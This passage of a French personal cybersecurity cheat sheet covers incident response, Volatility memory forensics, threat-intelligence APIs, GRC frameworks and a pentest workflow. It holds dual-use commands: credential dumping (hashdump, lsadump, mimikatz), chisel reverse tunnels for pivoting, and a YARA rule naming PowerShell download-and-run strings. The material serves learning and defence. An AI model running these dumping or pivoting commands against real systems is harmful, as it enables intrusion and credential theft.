netstat -tulnp                               # Connexions et services
ss -tulnp                                    # Idem moderne
lsof -i                                      # Tout le réseau
lsof -p PID                                  # Fichiers ouverts d'un processus
crontab -l                                   # Cron jobs du current user
cat /etc/crontab                             # Cron système
cat /etc/passwd                              # Users (chercher du nouveau)
ls -la /tmp /var/tmp /dev/shm                # Endroits suspects
find / -mtime -1 2>/dev/null | head -50      # Fichiers modifiés dans les 24h
find / -newer /tmp/marker 2>/dev/null        # Fichiers plus récents qu'un marker
find / -name "*.sh" -mtime -7 2>/dev/null    # Scripts récents
history                                      # Historique du shell
cat ~/.bash_history                          # Historique persisté
journalctl --since "1 hour ago"              # Logs récents
```

### Collecter les artefacts (timeline)

```bash
# Timeline complète avec FLS (TSK)
fls -r -m / disk_image.dd > body.txt
mactime -b body.txt -d > timeline.csv

# Plaso (super timeline)
log2timeline.py timeline.plaso disk_image.dd
psort.py -o l2tcsv timeline.plaso > timeline.csv

# Outils orientés response
GRR (Google Rapid Response)                  # Framework d'enquête à distance
osquery                                      # SQL pour interroger un OS
velociraptor                                 # Endpoint visibility
```

### Mémoire vive

```bash
# Linux : dumper la mémoire
sudo lime-forensics -m /dev/mem -o ram.lime  # LiME (Linux Memory Extractor)
sudo avml ram.lime                           # AVML (Microsoft)

# Windows : dumper la mémoire
DumpIt.exe                                   # Outil simple
winpmem.exe ram.raw                          # Alternative
FTK Imager                                   # GUI

# Analyser avec Volatility (cf section forensique)
```

### Hashing pour vérifier l'intégrité

```bash
md5sum fichier
sha1sum fichier
sha256sum fichier
sha256sum fichier > checksum.txt
sha256sum -c checksum.txt                    # Vérifier
find /important -type f -exec sha256sum {} \; > baseline.txt
```

### IOCs (Indicators of Compromise)

```bash
# Yara : détecter par règles
yara rules.yar /path/to/scan                 # Scanner avec une règle
yara -r rules.yar /                          # Récursif
yara-x scan rules.yar fichier                # Version Rust plus rapide

# Exemple de règle YARA
rule SuspiciousPowerShell {
    meta:
        description = "Detects suspicious PowerShell"
    strings:
        $a = "IEX(New-Object Net.WebClient)" nocase
        $b = "DownloadString" nocase
    condition:
        $a or $b
}

# Tester un hash de fichier suspect sur VirusTotal
curl --request GET \
  --url "https://www.virustotal.com/api/v3/files/HASH" \
  --header "x-apikey: API_KEY"
```

### Eradication et recovery

```bash
# Identifier les fichiers récemment modifiés (chercher la backdoor)
find / -type f -mtime -7 -ls 2>/dev/null | grep -v /proc | grep -v /sys

# Vérifier les comptes ajoutés
cat /etc/passwd | grep -v "/nologin\|/false"

# Vérifier les autorisations SSH ajoutées
find / -name "authorized_keys" 2>/dev/null
for f in $(find / -name "authorized_keys" 2>/dev/null); do echo "=== $f ==="; cat $f; done

# Vérifier les services persistants
systemctl list-unit-files --state=enabled
cat /etc/rc.local 2>/dev/null
ls -la /etc/init.d/

# Vérifier les modules kernel chargés
lsmod
modinfo nom_module

# Vérifier intégrité des binaires
debsums -c                                   # Debian/Ubuntu
rpm -Va                                      # Red Hat
```

---

## Memory forensics

Volatility complet en plus de la section forensique :

### Profile et plugins essentiels

```bash
# Linux profile creation
zip volatility/plugins/overlays/linux/Ubuntu2004.zip *
volatility --info | grep Linux

# Plugins essentiels Linux
volatility -f mem.raw --profile=LinuxUbuntu2004x64 linux_psaux
volatility -f mem.raw --profile=LinuxUbuntu2004x64 linux_netstat
volatility -f mem.raw --profile=LinuxUbuntu2004x64 linux_bash
volatility -f mem.raw --profile=LinuxUbuntu2004x64 linux_check_modules

# Plugins essentiels Windows
volatility -f mem.raw --profile=Win10x64 pslist                  # Processus
volatility -f mem.raw --profile=Win10x64 pstree                  # Arbre
volatility -f mem.raw --profile=Win10x64 cmdline                 # Lignes de commande
volatility -f mem.raw --profile=Win10x64 dlllist -p PID          # DLLs d'un process
volatility -f mem.raw --profile=Win10x64 handles -p PID          # Handles
volatility -f mem.raw --profile=Win10x64 filescan                # Tous les fichiers en mémoire
volatility -f mem.raw --profile=Win10x64 dumpfiles -Q OFFSET -D out/
volatility -f mem.raw --profile=Win10x64 connections             # Connexions
volatility -f mem.raw --profile=Win10x64 netscan                 # Network scan moderne
volatility -f mem.raw --profile=Win10x64 hashdump                # Dumper SAM
volatility -f mem.raw --profile=Win10x64 lsadump                 # LSA secrets
volatility -f mem.raw --profile=Win10x64 cachedump               # Domain cached creds
volatility -f mem.raw --profile=Win10x64 malfind                 # Code injection
volatility -f mem.raw --profile=Win10x64 yarascan -y rules.yar   # Scanner avec YARA
volatility -f mem.raw --profile=Win10x64 mftparser               # MFT
volatility -f mem.raw --profile=Win10x64 hivelist                # Registry hives
volatility -f mem.raw --profile=Win10x64 hashdump -y HIVE_VIRT_OFFSET -s SYSTEM
volatility -f mem.raw --profile=Win10x64 timeliner               # Timeline
volatility -f mem.raw --profile=Win10x64 mimikatz                # Plugin externe
```

---

## Threat intelligence

### OpenCTI

```bash
# Lancer
docker compose up -d

# Interface web sur http://localhost:4000
# API REST + GraphQL

# Importer des feeds (MISP, Mandiant, Recorded Future...)
# Travailler avec STIX 2.1 (Structured Threat Information Expression)
```

### MISP

```bash
# Plateforme de partage d'IOCs
# misp.example.com (interface web)
# API REST documentée

# Avec curl
curl -X POST https://misp/events \
  -H "Authorization: API_KEY" \
  -H "Accept: application/json" \
  -d '{"Event": {"info": "Phishing campaign"}}'
```

### MITRE ATT&CK lookup

```bash
# Outils en ligne
# attack.mitre.org : référence complète
# attack-navigator : visualiser des techniques

# CLI
pip install mitreattack-python
python -c "from mitreattack.stix20 import MitreAttackData; m = MitreAttackData('./enterprise-attack.json'); print(m.get_techniques_used_by_group_with_name('APT29')[0])"
```

### IOCs - Multiple sources

```bash
# AbuseIPDB
curl -G https://api.abuseipdb.com/api/v2/check \
  -H "Key: API_KEY" \
  -H "Accept: application/json" \
  -d "ipAddress=8.8.8.8"

# AlienVault OTX (Open Threat Exchange)
curl https://otx.alienvault.com/api/v1/indicators/IPv4/8.8.8.8/general \
  -H "X-OTX-API-KEY: API_KEY"

# VirusTotal
curl --header "x-apikey: API_KEY" \
  "https://www.virustotal.com/api/v3/ip_addresses/8.8.8.8"

# Shodan
shodan host 8.8.8.8
curl "https://api.shodan.io/shodan/host/8.8.8.8?key=API_KEY"
```

---

## GRC

### Frameworks à connaître par cœur

* **ISO 27001 / 27002** : Information Security Management System
* **NIST CSF** : Cybersecurity Framework (Identify, Protect, Detect, Respond, Recover)
* **NIST 800-53** : Security and Privacy Controls
* **CIS Controls v8** : 18 controls prioritisées
* **PCI DSS** : si paiements par carte
* **SOC 2** : pour les services cloud
* **HIPAA** : santé (US)
* **GDPR / RGPD** : données personnelles (UE)
* **ANSSI** : référentiels français (PSSI-MCAS, EBIOS RM, RGS)

### EBIOS Risk Manager (méthode ANSSI)

5 ateliers :
1. Cadrage et socle de sécurité
2. Sources de risque
3. Scénarios stratégiques
4. Scénarios opérationnels
5. Traitement du risque

Outil officiel : Risk Manager ANSSI (open source)

### Outils GRC

```bash
# OpenSCAP (audit de configuration)
oscap-vulnerability-scan
oscap xccdf eval --profile cis_l1_server scap.xml

# Lynis (audit Linux)
lynis audit system
lynis audit system --quick

# CIS-CAT (audit configuration)
./CIS-CAT.sh

# Wazuh (compliance dashboard)
# Interface web avec dashboards PCI, GDPR, HIPAA, NIST...

# Compliance-as-code
chef inspec exec compliance-profile
ansible-playbook compliance.yml
```

### Inventory et asset management

```bash
# Linux
inxi -F                                      # Hardware complet
lshw                                         # Hardware
dmidecode                                    # Infos BIOS et matériel
hwinfo --short
inventory-cli                                # OCS Inventory

# OCS Inventory NG
# Centralized asset management
# Agent + serveur

# GLPI (ITAM open source)
# Tickets, inventaire, contrats
```

### Document templates utiles

* **Politique de sécurité** (PSSI)
* **Charte informatique**
* **Plan de continuité d'activité (PCA)** et **plan de reprise (PRA)**
* **Procédure de gestion des incidents**
* **Registre des activités de traitement (RGPD)**
* **Analyse d'impact relative à la protection des données (AIPD)**
* **Statement of Applicability (SoA)** pour ISO 27001
* **Risk Treatment Plan (RTP)**

---

## Petits utilitaires bonus

### CTFs et challenges

```bash
# Burp Suite intercepter et modifier
# Wireshark pour le réseau
# Ghidra / IDA pour le reverse engineering
# gdb / pwndbg pour le debugging avancé
gdb-pwndbg                                   # Avec extensions de pwn
peda                                         # Idem
gef                                          # Idem alternative

# pwntools (Python)
from pwn import *
p = process('./challenge')
p.sendline('payload')
print(p.recv())

# Radare2 (reverse engineering CLI)
r2 -A binary
r2 -d binary                                 # Debug mode

# Ghidra (GUI)
ghidra
```

### Tunnels et pivoting

```bash
# Chisel (TCP/UDP tunnel)
chisel server -p 8000 --reverse              # Côté attaquant
chisel client IP:8000 R:1080:socks           # Côté pivot

# ngrok (exposer un service local sur Internet)
ngrok http 8080
ngrok tcp 4444

# Proxychains (faire passer le trafic dans un proxy)
proxychains nmap target                      # Nmap à travers proxy
# Edit /etc/proxychains.conf pour ajouter SOCKS

# SSH dynamic forwarding (déjà vu)
ssh -D 1080 user@host                        # SOCKS5 sur 1080

# socat (relais réseau couteau suisse)
socat TCP-LISTEN:8080,fork TCP:target:80    # Forward
socat - TCP4:host:port                      # Connexion comme nc
```

### Anonymisation

```bash
# Tor
torsocks commande                            # Lancer une commande via Tor
proxychains commande                         # Idem (config proxychains pour Tor)
curl --socks5 127.0.0.1:9050 https://check.torproject.org

# VPN CLI
openvpn config.ovpn
wireguard wg-quick up wg0

# Vérifier mon IP publique
curl ifconfig.me
curl ipinfo.io
curl httpbin.org/ip
```

---

## Workflow de référence pour un pentest

### Étape 1 : Reconnaissance passive
* OSINT (Google, LinkedIn, Shodan, crt.sh)
* whois, DNS enum
* Sous-domaines avec amass/subfinder
* Recherche de creds leakées (HaveIBeenPwned)

### Étape 2 : Reconnaissance active
* Nmap : ports + versions
* HTTP probing (whatweb, wappalyzer)
* Énumération de directories (gobuster, ffuf)
* Énumération SMB/LDAP si AD

### Étape 3 : Découverte de vulnérabilités
* Nuclei templates
* Searchsploit pour les versions identifiées
* Manuel : tester les inputs (SQLi, XSS, LFI...)
* Burp Suite pour intercepter

### Étape 4 : Exploitation
* Selon la vuln trouvée
* Reverse shell ou web shell
* sqlmap / autres outils automatisés

### Étape 5 : Post-exploitation
* Énumération (linpeas, winpeas)
* PrivEsc (sudo, SUID, kernel)
* Pivoting si réseau
* Persistance (cron, service, autorun)

### Étape 6 : Rapport
* CVE références
* CVSS scoring
* Recommandations claires
* Preuve (screenshots, hashes, scripts)

---

## Ressources et formations

### Plateformes de pratique

* [HackTheBox](https://hackthebox.com)
* [TryHackMe](https://tryhackme.com)
* [PortSwigger Web Security Academy](https://portswigger.net/web-security)
* [PentesterLab](https://pentesterlab.com)
* [VulnHub](https://vulnhub.com)
* [Root Me](https://root-me.org)
* [Cyber Defenders](https://cyberdefenders.org) (Blue team)
* [LetsDefend](https://letsdefend.io) (SOC)

### Documentations

* [HackTricks](https://book.hacktricks.xyz) : référence absolue offensif
* [GTFOBins](https://gtfobins.github.io) : PrivEsc Linux
* [LOLBAS](https://lolbas-project.github.io) : binaires Windows abusables
* [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings) : payloads
* [The Hacker's Recipes](https://thehacker.recipes) : AD attacks
* [OWASP Cheat Sheets](https://cheatsheetseries.owasp.org)

### Certifications par étape

* **Débutant** : CompTIA Security+, ISC² CC, eJPT
* **Intermédiaire** : CEH, PenTest+, GIAC GSEC
* **Avancé** : OSCP, CRTP, GIAC GPEN
* **Spécialisation** : GCFA (forensics), GREM (reverse), OSEP, OSED, OSEE

### Pour ma cible GRC

* ISO 27001 Lead Implementer (PECB)
* ISO 27001 Lead Auditor
* CISM (ISACA)
* CRISC (ISACA)
* CISA (ISACA)

---

*Cheat sheet maître — Pierre Menard*
*Sources : Jedha, HackTricks, TryHackMe, OWASP, ANSSI, expérience pratique*
*Dernière révision : 23 mai 2026*

